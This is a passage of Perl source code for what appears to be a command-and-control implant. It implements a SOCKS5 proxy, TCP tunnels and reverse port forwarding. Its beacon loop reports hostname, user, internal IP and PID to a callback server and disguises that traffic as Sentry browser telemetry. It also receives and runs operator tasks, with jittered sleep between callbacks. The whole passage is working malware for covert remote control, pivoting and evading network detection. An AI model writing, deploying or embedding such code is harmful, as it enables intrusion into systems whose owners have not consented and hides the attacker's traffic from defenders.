        return 0 if !defined $n || $n < $plen;
        my $client_password = $data;
        
        # Verify credentials
        if ($client_username ne $username || $client_password ne $password) {
            log_socks5($port, "Authentication failed for user: $client_username");
            $client->syswrite(pack('CC', 1, 1));  # Auth failed
            return 0;
        }
        
        log_socks5($port, "Authentication successful for user: $client_username");
        # Auth successful
        $client->syswrite(pack('CC', 1, 0));
    }
    
    # Read connection request
    $n = $client->sysread($data, 4);
    return 0 if !defined $n || $n < 4;
    
    my ($ver, $cmd, $rsv, $atyp) = unpack('CCCC', $data);
    return 0 if $ver != 5;
    return 0 if $cmd != 1;  # Only support CONNECT command
    
    # Read destination address
    my ($dest_addr, $dest_port);
    
    if ($atyp == 1) {
        # IPv4 address
        $n = $client->sysread($data, 4);
        return 0 if !defined $n || $n < 4;
        $dest_addr = join('.', unpack('CCCC', $data));
    } elsif ($atyp == 3) {
        # Domain name
        $n = $client->sysread($data, 1);
        return 0 if !defined $n || $n < 1;
        my $addr_len = unpack('C', $data);
        
        $n = $client->sysread($data, $addr_len);
        return 0 if !defined $n || $n < $addr_len;
        $dest_addr = $data;
    } elsif ($atyp == 4) {
        # IPv6 address
        $n = $client->sysread($data, 16);
        return 0 if !defined $n || $n < 16;
        $dest_addr = join(':', unpack('(H4)*', $data));
    } else {
        # Unsupported address type
        $client->syswrite(pack('CCCC', 5, 8, 0, 1) . pack('CCCCCC', 0, 0, 0, 0, 0, 0));
        return 0;
    }
    
    # Read destination port
    $n = $client->sysread($data, 2);
    return 0 if !defined $n || $n < 2;
    $dest_port = unpack('n', $data);
    
    log_socks5($port, "CONNECT request to $dest_addr:$dest_port");
    
    # Connect to destination
    my $remote = IO::Socket::INET->new(
        PeerAddr => $dest_addr,
        PeerPort => $dest_port,
        Proto    => 'tcp',
        Timeout  => 10,
    ) or do {
        log_socks5($port, "FAILED to connect to $dest_addr:$dest_port - $!");
        $client->syswrite(pack('CCCC', 5, 5, 0, 1) . pack('CCCCCC', 0, 0, 0, 0, 0, 0));
        return 0;
    };
    
    log_socks5($port, "SUCCESS connected to $dest_addr:$dest_port");
    # Connection successful - send success reply
    my $reply = pack('CCCC', 5, 0, 0, 1) . pack('CCCCCC', 0, 0, 0, 0, 0, 0);
    $client->syswrite($reply);
    
    # Relay data between client and remote
    relay_socks5_data($client, $remote, $port, "$dest_addr:$dest_port");
    
    $remote->close();
    return 0;  # Close client connection after relay
}

# Relay data between SOCKS5 client and remote server
sub relay_socks5_data {
    my ($client, $remote, $port, $dest) = @_;
    
    my $log_callback = sub {
        my ($event, $sent, $recv) = @_;
        my $msg = $event eq 'timeout' 
            ? "Relay timeout for $dest (sent: $sent, recv: $recv)"
            : "Connection closed for $dest (sent: $sent, recv: $recv)";
        log_socks5($port, $msg);
    };
    
    bidirectional_relay($client, $remote, 8192, 30, $log_callback);
}

#endregion SOCKS5 Proxy Server

#region Tunnel Handling
# Tunnel command constants
use constant {
    COMMAND_TUNNEL_START_TCP => 1,
    COMMAND_TUNNEL_START_UDP => 2,
    COMMAND_TUNNEL_WRITE_TCP => 3,
    COMMAND_TUNNEL_WRITE_UDP => 4,
    COMMAND_TUNNEL_CLOSE     => 5,
    COMMAND_TUNNEL_REVERSE   => 6,
    COMMAND_TUNNEL_ACCEPT    => 7,
};

# Active tunnel connections: channelId => { socket, to_child_pipe, from_child_pipe, pid, select, buffer }
my %tunnel_connections = ();

# Outgoing tunnel data queue (to be sent to teamserver)
my @tunnel_outgoing_queue = ();

# Reverse port forward listeners: tunnelId => { port, socket }
my %rportfwd_listeners = ();

# Immediate results to be sent in next callback (global for use in subroutines)
my @immediate_results = ();

# Handle tunnel command from teamserver
sub handle_tunnel_command {
    my ($task_id, $cmd_array) = @_;
    
    return unless ref($cmd_array) eq 'ARRAY' && @$cmd_array > 0;
    
    my $command = $cmd_array->[0];
    
    if ($command == COMMAND_TUNNEL_START_TCP) {
        my ($cmd, $channel_id, $address, $port) = @$cmd_array;
        tunnel_start_tcp($channel_id, $address, $port);
    }
    elsif ($command == COMMAND_TUNNEL_WRITE_TCP) {
        my ($cmd, $channel_id, $data_len, $data) = @$cmd_array;
        # Data comes base64 encoded from JSON, decode it
        my $decoded_data = decode_base64($data);
        tunnel_write_tcp($channel_id, $decoded_data);
    }
    elsif ($command == COMMAND_TUNNEL_CLOSE) {
        my ($cmd, $channel_id) = @$cmd_array;
        
        # Check if it's a reverse port forward listener
        if (exists $rportfwd_listeners{$channel_id}) {
            tunnel_stop_reverse($channel_id);
        } else {
            tunnel_close($channel_id);
        }
    }
    elsif ($command == COMMAND_TUNNEL_REVERSE) {
        my ($cmd, $tunnel_id, $port) = @$cmd_array;
        tunnel_start_reverse($tunnel_id, $port);
    }
    # Note: COMMAND_TUNNEL_ACCEPT is not used for reverse port forwards
    # The agent registers the connection immediately and the teamserver accepts it via TsTunnelConnectionAccept
}

# Start a TCP tunnel connection
sub tunnel_start_tcp {
    my ($channel_id, $address, $port) = @_;
    
    # Create pipes for bidirectional communication with child
    pipe(my $child_read, my $parent_write) or return;
    pipe(my $parent_read, my $child_write) or return;
    
    # Enable autoflush on pipes
    my $old_fh = select($parent_write); $| = 1; select($old_fh);
    $old_fh = select($child_write); $| = 1; select($old_fh);
    
    # Make parent's read pipe non-blocking
    use Fcntl qw(F_GETFL F_SETFL O_NONBLOCK);
    my $flags = fcntl($parent_read, F_GETFL, 0);
    fcntl($parent_read, F_SETFL, $flags | O_NONBLOCK);
    
    my $pid = fork();
    if (!defined $pid) {
        return;
    }
    
    if ($pid == 0) {
        # Child process - close parent's ends of pipes
        close($parent_write);
        close($parent_read);
        
        # Create connection to target
        my $socket = IO::Socket::INET->new(
            PeerAddr => $address,
            PeerPort => $port,
            Proto    => 'tcp',
            Timeout  => 10,
        ) or do {
            my $msg = pack('N', $channel_id) . pack('C', 0);  # 0 = failed
            syswrite($child_write, $msg);
            close($child_write);
            close($child_read);
            exit(1);
        };
        
        # Enable autoflush on socket
        $socket->autoflush(1);
        
        # Send connection success
        my $msg = pack('N', $channel_id) . pack('C', 1);  # 1 = success
        syswrite($child_write, $msg);
        
        # Relay data bidirectionally
        tunnel_child_relay($channel_id, $socket, $child_read, $child_write);
        
        $socket->close();
        close($child_write);
        close($child_read);
        exit(0);
    }
    
    # Parent process - close child's ends of pipes
    close($child_read);
    close($child_write);
    
    # Track the tunnel
    $tunnel_connections{$channel_id} = {
        pid => $pid,
        address => $address,
        port => $port,
        to_child => $parent_write,
        from_child => $parent_read,
        select => IO::Select->new($parent_read),
        buffer => '',  # Buffer for partial messages
        connected => 0,  # Track connection status
        last_activity => time(),  # Track last activity time
    };
}

# Child process: relay between target socket and parent pipes
sub tunnel_child_relay {
    my ($channel_id, $socket, $read_pipe, $write_pipe) = @_;
    
    my $select = IO::Select->new($socket, $read_pipe);
    
    while (my @ready = $select->can_read()) {
        foreach my $handle (@ready) {
            my $data;
            my $n = sysread($handle, $data, 8192);
            
            if (!defined $n || $n == 0) {
                return;
            }
            
            if ($handle == $socket) {
                my $msg = pack('N', $channel_id) . pack('N', $n) . $data;
                syswrite($write_pipe, $msg);
            } else {
                syswrite($socket, $data);
            }
        }
    }
}

# Write data to tunnel (from teamserver to target)
sub tunnel_write_tcp {
    my ($channel_id, $data) = @_;
    
    return unless exists $tunnel_connections{$channel_id};
    
    my $tunnel = $tunnel_connections{$channel_id};
    
    # Write data to child process pipe
    eval {
        my $written = syswrite($tunnel->{to_child}, $data);
        if (!defined $written) {
            tunnel_close($channel_id);
        } else {
            $tunnel->{last_activity} = time();
        }
    };
    if ($@) {
        tunnel_close($channel_id);
    }
}

# Close tunnel
sub tunnel_close {
    my ($channel_id) = @_;
    
    if (exists $tunnel_connections{$channel_id}) {
        my $tunnel = $tunnel_connections{$channel_id};
        
        # Close pipes
        close($tunnel->{to_child}) if $tunnel->{to_child};
        close($tunnel->{from_child}) if $tunnel->{from_child};
        
        # Kill child process
        kill('TERM', $tunnel->{pid});
        waitpid($tunnel->{pid}, POSIX::WNOHANG());
        
        delete $tunnel_connections{$channel_id};
    }
}

# Start reverse port forward listener
sub tunnel_start_reverse {
    my ($tunnel_id, $listen_port) = @_;
    
    # Create listening socket in parent process
    my $listener = IO::Socket::INET->new(
        LocalPort => $listen_port,
        Listen    => 5,
        ReuseAddr => 1,
        Proto     => 'tcp',
        Blocking  => 0,  # Non-blocking
    );
    
    return unless $listener;
    
    # Track the listener
    $rportfwd_listeners{$tunnel_id} = {
        port => $listen_port,
        socket => $listener,
    };
}

# Check for new reverse port forward connections
sub tunnel_check_reverse_connections {
    foreach my $tunnel_id (keys %rportfwd_listeners) {
        my $listener_info = $rportfwd_listeners{$tunnel_id};
        my $listener = $listener_info->{socket};
        
        # Try to accept a connection (non-blocking)
        my $client = $listener->accept();
        next unless $client;
        
        # Generate a unique channel ID for this connection
        my $channel_id = int(rand(2**32));
        
        # Create pipes for communication with child
        pipe(my $child_read, my $parent_write) or do {
            $client->close();
            next;
        };
        pipe(my $parent_read, my $child_write) or do {
            close($child_read);
            close($parent_write);
            $client->close();
            next;
        };
        
        # Enable autoflush
        my $old_fh = select($parent_write); $| = 1; select($old_fh);
        $old_fh = select($child_write); $| = 1; select($old_fh);
        
        # Fork child to handle this connection
        my $pid = fork();
        
        if (!defined $pid) {
            close($child_read);
            close($parent_write);
            close($parent_read);
            close($child_write);
            $client->close();
            next;
        }
        
        if ($pid == 0) {
            # Child process
            close($parent_write);
            close($parent_read);
            
            # Relay between client socket and pipes
            tunnel_child_relay($channel_id, $client, $child_read, $child_write);
            
            $client->close();
            close($child_write);
            close($child_read);
            exit(0);
        }
        
        # Parent process
        close($child_read);
        close($child_write);
        $client->close();
        
        # Make parent's read pipe non-blocking
        use Fcntl qw(F_GETFL F_SETFL O_NONBLOCK);
        fcntl($parent_read, F_SETFL, O_NONBLOCK);
        
        # Create select object for this pipe
        my $select = IO::Select->new($parent_read);
        
        # Register this tunnel connection immediately with the generated channel_id
        # The teamserver will use this channel_id returned by TsTunnelUpdateRportfwd
        $tunnel_connections{$channel_id} = {
            pid => $pid,
            to_child => $parent_write,
            from_child => $parent_read,
            select => $select,
            buffer => '',
            connected => 1,
            last_activity => time(),
            tunnel_id => $tunnel_id,
        };
        
        # Send notification to teamserver about the new reverse connection
        my $json_pp = JSON::PP->new->utf8;
        my $task_json = $json_pp->encode({
            taskId => "$tunnel_id",
            type => 3,  # TYPE_TUNNEL
            data => $json_pp->encode([COMMAND_TUNNEL_REVERSE, 1, $channel_id]),
        });
        push @immediate_results, $task_json;
    }
}

# Stop reverse port forward listener
sub tunnel_stop_reverse {
    my ($tunnel_id) = @_;
    
    if (exists $rportfwd_listeners{$tunnel_id}) {
        my $listener = $rportfwd_listeners{$tunnel_id};
        
        # Close listening socket
        $listener->{socket}->close();
        
        delete $rportfwd_listeners{$tunnel_id};
    }
}

# Read data from all active tunnels (called before each callback)
sub tunnel_read_all {
    
    my $current_time = time();
    my $idle_timeout = 60;  # idle time before closing
    
    # Check for dead children and idle connections
    foreach my $channel_id (keys %tunnel_connections) {
        my $tunnel = $tunnel_connections{$channel_id};
        
        # Check if child has exited
        my $result = waitpid($tunnel->{pid}, POSIX::WNOHANG());
        if ($result > 0) {
            close($tunnel->{to_child}) if $tunnel->{to_child};
            close($tunnel->{from_child}) if $tunnel->{from_child};
            delete $tunnel_connections{$channel_id};
            next;
        }
        
        # Check for idle timeout (only after connection is established)
        #if ($tunnel->{connected}) {
        #    my $idle_time = $current_time - $tunnel->{last_activity};
        #    if ($idle_time > $idle_timeout) {
        #        print STDERR "[TUNNEL] Channel $channel_id idle for ${idle_time}s, closing\n";
        #        tunnel_close($channel_id);
        #        next;
        #    }
        #}
    }
    
    foreach my $channel_id (keys %tunnel_connections) {
        my $tunnel = $tunnel_connections{$channel_id};
        
        # Check if data is available from child
        my @ready = $tunnel->{select}->can_read(0);  # Non-blocking
        
        foreach my $handle (@ready) {
            my $data;
            my $n = sysread($handle, $data, 8192);
            
            if (defined $n && $n > 0) {
                # Append to buffer
                $tunnel->{buffer} .= $data;
                
                # Process messages from buffer
                while (1) {
                    # Check if we haven't received connection status yet
                    if (!$tunnel->{connected}) {
                        # Expecting: channel_id (4 bytes) + status (1 byte)
                        last if length($tunnel->{buffer}) < 5;
                        
                        my ($recv_channel_id, $status) = unpack('NC', substr($tunnel->{buffer}, 0, 5));
                        $tunnel->{buffer} = substr($tunnel->{buffer}, 5);
                        
                        if ($status == 1) {
                            $tunnel->{connected} = 1;
                            $tunnel->{last_activity} = time();
                            # Send connection success to teamserver (empty data signals success)
                            push @tunnel_outgoing_queue, {
                                channel_id => $recv_channel_id,
                                data => '',
                            };
                        } else {
                            # Connection failed, close tunnel
                            tunnel_close($channel_id);
                            last;
                        }
                    } else {
                        # Expecting: channel_id (4 bytes) + length (4 bytes) + data
                        last if length($tunnel->{buffer}) < 8;
                        
                        my ($recv_channel_id, $data_len) = unpack('NN', substr($tunnel->{buffer}, 0, 8));
                        
                        # Check if we have the complete data
                        last if length($tunnel->{buffer}) < 8 + $data_len;
                        
                        my $payload = substr($tunnel->{buffer}, 8, $data_len);
                        $tunnel->{buffer} = substr($tunnel->{buffer}, 8 + $data_len);
                        
                        # Update activity timestamp
                        $tunnel->{last_activity} = time();
                        
                        # Queue data to send back to teamserver
                        push @tunnel_outgoing_queue, {
                            channel_id => $recv_channel_id,
                            data => $payload,
                        };
                    }
                }
            } elsif (defined $n && $n == 0) {
                # Pipe closed, tunnel is dead
                tunnel_close($channel_id);
            }
        }
    }
}

# Get tunnel data to send to teamserver
sub tunnel_get_outgoing_data {
    my @data = @tunnel_outgoing_queue;
    @tunnel_outgoing_queue = ();
    
    return \@data;
}

#endregion Tunnel Handling

#region Network Communication
# Get initial system information
sub get_initial_data {
    my $hostname_val = hostname();
    my $id_info = get_id_info();
    my $username = $id_info->{user};
    my $domain = "";
    
    my $internal_ip = "";
    my $sock_test = IO::Socket::INET->new(
        PeerAddr => '8.8.8.8',
        PeerPort => 53,
        Proto    => 'udp',
    );
    if ($sock_test) {
        $internal_ip = $sock_test->sockhost();
        close($sock_test);
    }
    
    my $process_name = $0;
    my $pid = $$;
    
    return {
        domain       => $domain,
        username     => $username,
        computer     => $hostname_val,
        internal_ip  => $internal_ip,
        process_name => $process_name,
        pid          => $pid,
        sleep        => $sleep_time,
        jitter       => $jitter_percent,
    };
}

# Parse URL into components
sub parse_url {
    my ($url) = @_;
    
    my ($scheme, $host, $port, $path) = ("http", "", 80, "/");
    
    if ($url =~ m{^(https?)://([^/:]+)(?::(\d+))?(/.*)?$}) {
        $scheme = $1;
        $host = $2;
        $port = $3 || ($scheme eq 'https' ? 443 : 80);
        $path = $4 || '/';
    }
    
    return ($scheme, $host, $port, $path);
}

# Make HTTP POST request (helper for network communication)
sub make_http_request {
    my ($host, $port, $path, $body) = @_;
    
    my $sock = IO::Socket::INET->new(
        PeerHost => $host,
        PeerPort => $port,
        Timeout  => 10,
    );
    
    unless ($sock) {
        warn "Failed to connect to $host:$port: $!\n";
        return undef;
    }
    
    my $request = join("\r\n",
        "POST $path HTTP/1.1",
        "Host: $host",
        "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Content-Type: application/json",
        "Content-Length: " . length($body),
        "Connection: close",
        "",
        $body
    );
    
    print $sock $request;
    my $response = do { local $/; <$sock> };
    close $sock;
    
    return $response;
}

# Send data to C2 server
sub send_data {
    my ($url_str, $hex_beat, $hex_data, $initial_hex) = @_;
    
    my ($scheme, $host, $port, $path) = parse_url($url_str);
    my $event_id = $hex_beat . (defined $initial_hex ? $initial_hex : "");
    
    my $json = JSON::PP->new->utf8;
    my $line1 = $json->encode({
        event_id => $event_id,
        sent_at => "2025-01-01T00:00:00.000Z",
        sdk => { name => "sentry.javascript.browser", version => "7.0.0" }
    });
    
    my $line2 = $json->encode({ type => "transaction" });
    
    my $line3 = $json->encode({
        contexts => {
            trace => { trace_id => "trace123456789abc", span_id => "span123456789abc", op => "pageload" }
        },
        spans => [{
            span_id => "span987654321def",
            op => "http.client",
            description => ($hex_data || ""),
            start_timestamp => 1704067200.000,
            timestamp => 1704067200.100,
            trace_id => "trace123456789abc"
        }],
        start_timestamp => 1704067200.000,
        timestamp => 1704067201.000,
        transaction => "/home",
        type => "transaction",
        platform => "javascript"
    });
    
    my $body = "$line1\n$line2\n$line3\n";
    return make_http_request($host, $port, $path, $body);
}

# Parse server response and extract tasks
sub parse_response {
    my ($response) = @_;
    return [] unless defined $response;
    
    my ($headers, $body) = split(/\r?\n\r?\n/, $response, 2);
    return [] unless defined $body;
    
    if ($headers =~ /Transfer-Encoding:\s*chunked/i) {
        my $decoded_body = "";
        my $pos = 0;
        
        while ($pos < length($body)) {
            my $newline_pos = index($body, "\r\n", $pos);
            if ($newline_pos == -1) {
                last;
            }
            
            my $chunk_size_hex = substr($body, $pos, $newline_pos - $pos);
            $pos = $newline_pos + 2;
            
            my $chunk_size = hex($chunk_size_hex);
            last if $chunk_size == 0;
            
            my $chunk_data = substr($body, $pos, $chunk_size);
            $decoded_body .= $chunk_data;
            $pos += $chunk_size + 2;
        }
        
        $body = $decoded_body;
    }
    
    my $json_data;
    eval {
        $json_data = JSON::PP->new->utf8->decode($body);
    };
    if ($@) {
        return [];
    }
    return [] unless $json_data;
    
    my $encoded_task_data = $json_data->{id} || "";
    if ($encoded_task_data eq "") {
        return [];
    }
    
    my $task_json = hex_to_str($encoded_task_data);
    
    my $task_data;
    eval {
        $task_data = JSON::PP->new->utf8->decode($task_json);
    };
    if ($@) {
        return [];
    }
    
    return $task_data || [];
}

#endregion Network Communication

#region Main Loop
# Configuration
my $CALLBACK_HOST = $ENV{CALLBACK_HOST} || "192.168.50.138";
my $CALLBACK_PORT = $ENV{CALLBACK_PORT} || "8080";

# Generate agent ID and beat
srand(time ^ $$);
my $agent_id = int(rand(2**31));
my $agent_type = 0x506f6c72;

my $beat_bytes = pack("V V", $agent_type, $agent_id);
my $hex_beat = str_to_hex($beat_bytes);

my $random_id = int(rand(2**31));
my $url_str = "http://${CALLBACK_HOST}:${CALLBACK_PORT}/api/${random_id}/envelope";

my $initial_data = get_initial_data();
my $initial_json = JSON::PP->new->utf8->encode($initial_data);
my $initial_hex = str_to_hex($initial_json);

my $is_initial = 1;

# Main communication loop
while (1) {
    # Check for new reverse port forward connections
    tunnel_check_reverse_connections();
    
    # Read data from all active tunnels
    tunnel_read_all();
    
    # Check for completed jobs and collect results
    my @completed_json = check_jobs();
    
    push @completed_json, @immediate_results;
    @immediate_results = ();
    
    # Get tunnel data to send back
    my $tunnel_data = tunnel_get_outgoing_data();
    
    # Build results array JSON (include both task results and tunnel data)
    my $hex_data = "";
    if (@completed_json || @$tunnel_data) {
        my @all_results;
        
        # Add task results
        push @all_results, @completed_json;
        
        # Add tunnel data as special result entries
        foreach my $tdata (@$tunnel_data) {
            my $tunnel_result = {
                type => 5,  # TYPE_PROXY_DATA
                channel_id => $tdata->{channel_id},
                data => encode_base64($tdata->{data}, ''),
            };
            my $tunnel_json = JSON::PP->new->utf8->encode($tunnel_result);
            push @all_results, $tunnel_json;
        }
        
        if (@all_results) {
            my $results_json = '[' . join(',', @all_results) . ']';
            $hex_data = str_to_hex($results_json);
        } else {
            $hex_data = str_to_hex("[]");
        }
    } else {
        $hex_data = str_to_hex("[]");
    }
    
    # Send data to server
    my $response = send_data(
        $url_str,
        $hex_beat,
        $hex_data,
        $is_initial ? $initial_hex : undef
    );
    
    $is_initial = 0;
    
    # Parse response and extract tasks
    my $tasks = parse_response($response);
    
    # Process new tasks
    if (ref($tasks) eq 'ARRAY') {
        foreach my $task (@$tasks) {
            my $task_id = $task->{task_id};
            
            my $json_data = decode_base64($task->{task_data} || "");

            my $data;
            eval {
                $data = JSON::PP->new->utf8->decode($json_data);
            };
            next if $@ || !$data;
            
            # Check if this is a tunnel command (array format)
            if (ref($data) eq 'ARRAY') {
                handle_tunnel_command($task_id, $data);
                next;
            }
            
            my $command = $data->{command} || "";
            
            if ($command) {
                # Handle stateful/quick/job-control commands immediately in parent process
                if ($command eq "cd" || $command eq "pwd" || $command eq "upload" || $command eq "sleep" || $command eq "id" || $command eq "jobs" || $command eq "jobout" || $command eq "jobkill" || $command eq "ps" || $command eq "kill" || $command eq "terminate") {
                    my $result = execute_command($command, $data, "$task_id");
                    my $result_json;
                    eval {
                        $result_json = JSON::PP->new->utf8->encode($result);
                    };
                    unless ($@) {
                        push @immediate_results, $result_json;
                    }
                } else {
                    # Start async job for other commands
                    start_job("$task_id", $command, $data);
                }
            }
        }
    }
    
    # Check if we should terminate after sending response
    exit(0) if $should_terminate;
    
    # Calculate sleep time with jitter
    my $actual_sleep = $sleep_time;
    if ($jitter_percent > 0) {
        my $jitter_amount = int($sleep_time * $jitter_percent / 100 * rand());
        $actual_sleep += $jitter_amount;
    }
    
    sleep($actual_sleep);
}

#endregion Main Loop
